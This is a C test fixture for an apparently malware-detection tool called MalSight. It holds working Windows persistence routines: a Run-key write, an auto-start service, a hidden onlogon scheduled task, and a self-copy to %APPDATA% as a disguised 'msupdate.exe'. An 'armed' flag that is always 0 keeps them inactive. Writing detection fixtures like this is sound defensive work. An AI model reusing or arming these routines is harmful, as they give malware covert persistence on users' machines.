/* MalSight static test corpus - persistence capability.
 *
 * INERT. `armed` is volatile and always 0. Names are MalSight-specific test
 * values. Expected findings: Run-key persistence (T1547.001), service
 * creation (T1543.003), a scheduled-task command line (T1053.005),
 * copying itself into the user profile.
 */
#include <windows.h>
#include <stdio.h>

static volatile int armed = 0;

static const char RUN_KEY[] = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char TASK_CMD[] =
    "schtasks /create /sc onlogon /tn MalSightTestTask /tr \"%APPDATA%\\msupdate.exe\"";

static void persist_run_key(const char *path)
{
    HKEY key;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, NULL, 0, KEY_SET_VALUE, NULL,
                        &key, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(key, "MalSightTest", 0, REG_SZ, (const BYTE *)path,
                       (DWORD)strlen(path) + 1);
        RegCloseKey(key);
    }
}

static void persist_service(const char *path)
{
    SC_HANDLE manager = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!manager)
        return;
    SC_HANDLE service = CreateServiceA(manager, "MalSightTestSvc", "MalSight Test Service",
                                       SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
                                       SERVICE_AUTO_START, SERVICE_ERROR_NORMAL, path,
                                       NULL, NULL, NULL, NULL, NULL);
    if (service) {
        StartServiceA(service, 0, NULL);
        CloseServiceHandle(service);
    }
    CloseServiceHandle(manager);
}

static void copy_self(char *target, size_t size)
{
    char self[MAX_PATH];
    char appdata[MAX_PATH];
    GetModuleFileNameA(NULL, self, sizeof self);
    GetEnvironmentVariableA("APPDATA", appdata, sizeof appdata);
    snprintf(target, size, "%s\\msupdate.exe", appdata);
    CopyFileA(self, target, FALSE);
}

int main(void)
{
    if (armed == 0x4D53) {
        char target[MAX_PATH];
        copy_self(target, sizeof target);
        persist_run_key(target);
        persist_service(target);
        WinExec(TASK_CMD, SW_HIDE);
    }
    puts("MalSight static test file (persistence capability). Inert.");
    return 0;
}
